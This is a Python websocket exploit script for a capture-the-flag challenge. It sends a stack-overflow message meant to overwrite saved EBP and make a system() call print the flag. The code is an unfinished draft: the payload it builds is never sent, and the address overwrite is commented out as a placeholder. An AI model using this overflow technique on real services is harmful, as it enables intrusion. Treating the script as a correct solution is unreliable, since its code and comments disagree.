#!/usr/bin/env python3
import websockets
import asyncio
import struct
import sys

async def exploit():
  wss_url = "wss://zjuctf.0ops.sjtu.cn/api/proxy/8c0a2ad0-f51a-4a62-a585-e81584eef0c3"
  
  try:
    print(f"[+] Connecting to {wss_url}")
    async with websockets.connect(wss_url) as websocket:
      print("[+] Connected successfully")

      response = await websocket.recv()
      print(f"[+] Initial response: {response}")

      # Step 1: Send option "2" with overflow payload
      print("[+] Sending option 2 with EBP overwrite payload...")

      payload = b"cat flag\x00"  # Our command string
      payload += b"A" * (62 - len(payload))  # Pad to 62 bytes (up to EBP)
      
      # Now overflow: we need to control where EBP points
      # We want EBP to point to our "cat flag" string in the buffer
      # When we later call system(), it will use [ebx + offset] 
      # But if we control EBP and the stack layout, we can make it point to our string
      
      # Calculate where our "cat flag" string is in memory
      # Typically the buffer is around 0xXXXXXX00, our string at start of buffer
      # We'll use a placeholder - you may need to adjust this
      # buffer_addr = 0xbffff000  # Example - find the real stack address
      
      # # Overwrite saved EBP to point to our command string
      # payload += struct.pack("<I", buffer_addr)  # Overwrite saved EBP
      # # payload += b"B" * 14  # Fill remaining 14 bytes (18-4)
      
      # Send option "2" with payload
      message = b"2 cat flag  1234567890123456789012345678901234567890123456789012"
      await websocket.send(message)

      response = await websocket.recv()
      print(f"[+] Overflow response: {response.hex()}")
      print(f"[+] Overflow response: {response}")
      
      # Step 2: Send option "1" to trigger system() call
      # print("[+] Sending option 1 to trigger system()...")
      await websocket.send(b"1")
      
      # Get the flag
      response = await websocket.recv()
      print(f"[+] Flag response: {response}")
      
      # Check for additional output
      try:
        additional = await asyncio.wait_for(websocket.recv(), timeout=2.0)
        print(f"[+] Additional output: {additional}")
      except asyncio.TimeoutError:
        print("[-] No additional data")
        
  except Exception as e:
    print(f"[-] Error: {e}")
    import traceback
    traceback.print_exc()

def main():
  print("WebSocket EBP Overwrite Exploit")
  asyncio.get_event_loop().run_until_complete(exploit())

if __name__ == "__main__":
  main()